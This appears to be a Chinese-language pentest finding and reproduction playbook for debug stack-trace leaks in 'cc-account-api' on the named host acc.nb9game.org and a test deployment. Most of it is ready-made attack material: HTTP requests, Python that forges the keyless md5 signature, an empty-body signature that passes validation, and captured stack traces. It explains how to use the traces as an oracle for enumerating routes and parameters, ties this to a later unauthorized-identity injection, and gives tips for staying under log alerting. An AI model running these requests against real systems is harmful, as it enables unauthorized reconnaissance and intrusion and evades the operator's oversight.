# cc-account-api debug 堆栈泄露（error-based recon 通道）

## 结论

`cc-account-api` 的**两份部署都开着 debug**：

- 生产：`acc.nb9game.org`（Webman/workerman + Symfony 组件，Cloudflare 前置）—— **HTTP 500** + 完整框架堆栈。
- 测试：`p1-account.*`（同一份 `cc-account-api` 代码）—— **HTTP 200** + 异常页，且 SignCheck 对空 body 放行。

任意无会话请求让业务代码抛未捕获异常，即回显完整 PHP 堆栈。泄露面：

| 类别 | 泄露内容 |
|---|---|
| 绝对部署路径 | `/cc-account-api/`（docroot）、`start.php`、`vendor/...` |
| 框架/组件 | `workerman/webman-framework`、`workerman/workerman`、`symfony/translation` |
| 中间件链（顺序） | 生产：`CORS.php(23)` → `HeaderInfo.php(32)` → `SignCheck.php(64)` → `Lang.php(13)`；测试：`CORS` → `HeaderInfo` → `SignCheck(31)` → `Lang` → `IpCheckCommon(43)` |
| 控制器与行号 | 生产 `LogReportController.php:310`；测试 `CommonController.php(123)` / `MarketingLogic.php:486` / `IndexController.php:27` / `WebController.php:197` |
| 框架内部文件+行号 | `Translator.php:441` / `Translator.php:134`、`support/Translation.php:102`、`App.php:319`、`Connection/TcpConnection.php:646`、`ApiResponse.php:70` |

用途：这是**错误型探测的高信噪比 oracle**。异常页的有无、异常类名、文件与行号变化，
可直接判定「路由是否存在、参数是否被消费、走到哪一层」，比盲枚举路由/参数快得多；
测试部署还直接给出控制器方法形参签名（`IndexController::test(string $uid)`、
`WebController::shorturl(string $code)`），是后续形参绑定注入的精确入口。

## 前置条件

1. 目标可达（Cloudflare 前置，源站为 PHP 常驻进程）。
2. **无需任何 Cookie / Token / 登录态**。
3. sign：

   生产（需构造 body）——无密钥 md5：

   ```
   sign = md5( "&".join( f"{k}={quote(v, safe='')}" for k in sorted(body) ) )
   ```
   key 字典序、value 先 `encodeURIComponent`、空串保持为空、不绑 host/path。

   测试部署——SignCheck 对空 body 取 `md5("")`：

   ```
   sign = d41d8cd98f00b204e9800998ecf8427e
   ```

4. 本机 DNS 常返回 fake-IP（198.18.x.x），必须：
   ```
   curl.exe --noproxy "*" --resolve <host>:443:<DoH 查到的真实 A>
   ```

## 复现步骤

### A. 生产 acc.nb9game.org

#### 0) 基线（证明接口存在、sign 校验通过）

```http
POST /api/customer/getMsgContent HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"lang":"en","sign":"<md5('lang=en')>"}
```

期望 `HTTP 200` + `{"code":0,...}`。基线不过就不要往下走 —— 200/404 说明 action 不对或 debug 已关。

#### 1) Symfony Translator 异常 → 绝对路径 + 中间件链

```http
POST /api/customer/getMsgContent HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"lang":"http://x/e1","sign":"f288a63db180869e4041afca4ed0b445"}
```

算 sign：

```python
import hashlib, urllib.parse
v = "http://x/e1"
print(hashlib.md5(("lang=" + urllib.parse.quote(v, safe="")).encode()).hexdigest())
# f288a63db180869e4041afca4ed0b445
```

实测响应（`HTTP/1.1 500`，2331B，节选）：

```
Symfony\Component\Translation\Exception\InvalidArgumentException:
Invalid "http://x/e1" locale.
in /cc-account-api/vendor/symfony/translation/Translator.php:441
#0 .../Translator.php(134): assertValidLocale()
#1 /cc-account-api/vendor/workerman/webman-framework/src/support/Translation.php(102)
#3 /cc-account-api/app/middleware/Lang.php(13)
#5 /cc-account-api/app/middleware/SignCheck.php(64)
#7 /cc-account-api/app/middleware/HeaderInfo.php(32)
#9 /cc-account-api/app/middleware/CORS.php(23)
#12 .../workerman/workerman/Connection/TcpConnection.php(646)
#20 /cc-account-api/start.php(4)
```

解读：`Lang` 中间件在 `SignCheck` 之后执行，直接用 body 的 `lang` 当 locale
→ 传 URL/任意非 locale 串必炸。这同时证明 **sign 已通过校验**（否则死在 SignCheck，
不会走到 Lang）。

#### 2) 业务控制器 TypeError → 控制器文件 + 精确行号

```http
POST /api/logReport/agentUrlUnline HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"uid":1,"device_id":"d","url":{"a":1},"event":"1","sign":"<对完整 body 重算>"}
```

实测响应（`HTTP/1.1 500`，2277B，节选）：

```
TypeError: trim(): Argument #1 ($string) must be of type string, array given
in /cc-account-api/app/controller/LogReportController.php:310
#1 .../webman-framework/src/App.php(319):
    app\controller\LogReportController->agentUrlUnline()
```

说明 `url` 被当成标量交给 `trim()`。同类手法可平移到 `/api/logReport/fcmToken`
等其它 action：把标量参数改成对象/数组，看谁在 `trim`/`strlen`/`strpos` 上炸。

### B. 测试部署 p1-account.<租户>.com（finding 935）

同一套 `cc-account-api` 代码的测试环境，debug 同样开启，且 SignCheck 对空 body
放行（`sign = md5("") = d41d8cd98f00b204e9800998ecf8427e`），因此完全不需要构造
body、不需要任何凭据，一个 GET 就能拿堆栈。

#### 1) 零凭据触发（GET + 空 body 签名）

```http
GET /api/common/gfnoaltidedknromawteo?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: p1-account.<租户>.com
User-Agent: Mozilla/5.0
Accept: */*
```

实测 `HTTP 200`（body 为异常页，2759B）：

```
ErrorException: trim(): Passing null to parameter #1 ($string) ...
in /cc-account-api/app/logic/MarketingLogic.php:486
#1 /cc-account-api/app/logic/MarketingLogic.php(486)
#2 /cc-account-api/app/controller/CommonController.php(123):
    app\logic\MarketingLogic::getDownloadInfo()
#5 /cc-account-api/app/middleware/IpCheckCommon.php(43)
#9 /cc-account-api/app/middleware/SignCheck.php(31)
#25 /cc-account-api/start.php(4)
```

注意中间件链比生产多一环 `IpCheckCommon`，且它在 `SignCheck` 之后、业务之前执行——
判断「哪些路径会被 IP 白名单拦」就看栈里有没有它。

#### 2) 第二处：控制器形参签名 oracle

```http
POST /api/index/test HTTP/1.1
Host: p1-account.<租户>.com
Content-Type: application/json

{"sign":"d41d8cd98f00b204e9800998ecf8427e"}
```

实测 `HTTP 200`（异常页 2305B）：

```
TypeError: app\controller\IndexController::test(): Argument #1 ($uid)
must be of type string, null given, called in
/cc-account-api/vendor/workerman/webman-framework/src/App.php on line 319
and defined in /cc-account-api/app/controller/IndexController.php:27
```

→ 直接读出 `IndexController::test(string $uid)` 的形参名与类型，后续形参绑定注入
（见条目 `webman-自动路由-形参绑定-未授权身份-id-注入-request-all-控制器形参`）
不用再猜名字/类型。

#### 3) 第三处：WebController.php:197

```
GET /api/web/shorturl?sign=d41d8cd98f00b204e9800998ecf8427e
→ 200，2309B 同类堆栈，栈顶 WebController.php:197（形参 string $code）
```

#### 4) 负控

```
GET /api/index/config?sign=d41d8cd98f00b204e9800998ecf8427e
→ 200 / 31B  {"code":100,"msg":"","data":{}}
```

不存在的路由返回固定 31B 空壳，不抛异常 —— 说明上面的堆栈只来自真实控制器，
不是统一错误页。5 个上传路由同样返回该空壳。

## 判据

| 实验 | 期望 | 判定 |
|---|---|---|
| 正常 body（lang=en） | 200 + code:0 | 基线与接口存在性 |
| lang=http://x/e1 + 正确 sign | 500 + Translator 堆栈 + `/cc-account-api/` | debug 开启 + 绝对路径泄露 |
| url 传对象 | 500 + TypeError + `LogReportController.php:310` | 业务层错误同样回显 |
| sign 改全 0 | `{"code":90}` | 签名确实被强校验（异常发生在校验之后） |
| 测试部署 GET + sign=md5("") | 200 + 异常页 + `MarketingLogic.php:486` | 空 body 签名直通 + debug 开启 |
| 测试部署不存在的 action | 200 + 31B `{"code":100,"msg":"","data":{}}` | 负控，排除「随便都抛异常」 |
| 响应头 | `Server: cloudflare` + `CF-RAY` | 证明是源站应用响应，不是 CDN 伪造页 |

几条一起看：**异常页是应用层真实报错，不是 WAF/CDN 生成**。

## 泄露之后怎么用（只读、无副作用）

1. **路由存在性**：对候选 `/api/<controller>/<action>` 打一发合法 sign 的畸形请求；
   异常页→存在且进入业务逻辑，固定空壳/404→不存在，`code:90`→sign 错。
2. **参数名/类型**：把某字段从标量改对象或删掉，看 `TypeError`/`Missing input parameter`
   是否指名道姓（webman 会自动提示形参名与类型）。
3. **中间件归属**：看栈里异常落在哪个 middleware，判断该路径是否走 `SignCheck`/`Lang`/
   `IpCheckCommon`/权限中间件——这决定后面还能不能无会话直取数据。
4. **不要**把异常页当注入/越权成立证据。它只证明类型/路由/层归属；
   数据面成立要另拿 200 + 真实业务字段。

## 失败时的常见原因

- **正常 200 业务 JSON 而非异常页**：debug 已关（生产常见），或该 action 自己 catch
  了异常并归一化返回。
- **404 / 空体**：action 名不对（Webman 自动路由对大小写/命名敏感）。
- **`{"code":90}`**：sign 算错——漏字段/多字段、value 没 quote、空串写成 `None`、
  `apkType` 与 `apk_type` 混用；嵌套对象（`url`）的参与形式必须按抓包原文复算。
- **526 / 连接超时**：本地 DNS 是 fake-IP 且没 `--resolve`；或 CF→源站链路本身不可用。
- **403**：被 Cloudflare/WAF 规则拦（缺 `Content-Type: application/json`、
  body 与 sign 不一致被当异常请求）。
- **错误页被日志告警**：debug 堆栈通常落 error log，探针尽量少打、串行、间隔 ≥1s。

## 两份部署差异速记

| 项 | acc.nb9game.org（生产） | p1-account.*（测试） |
|---|---|---|
| 触发方式 | 需构造 body + 正确 sign | GET + `sign=md5("")` 即可 |
| 状态码 | 500 | 200（异常页） |
| 中间件链 | CORS→HeaderInfo→SignCheck→Lang | CORS→HeaderInfo→SignCheck→Lang→**IpCheckCommon** |
| 泄露点 | LogReport 等业务控制器 | Common/Marketing/Index/Web 控制器 + Logic 层 |
| 未知路由 | 404/空体 | 200 + 31B `{"code":100,...}` |

## 脱敏说明

原始响应中的内部路径、组件路径与行号是本漏洞的泄露内容，按原文保留以便对照；
未涉及任何账号、口令、token 或私钥。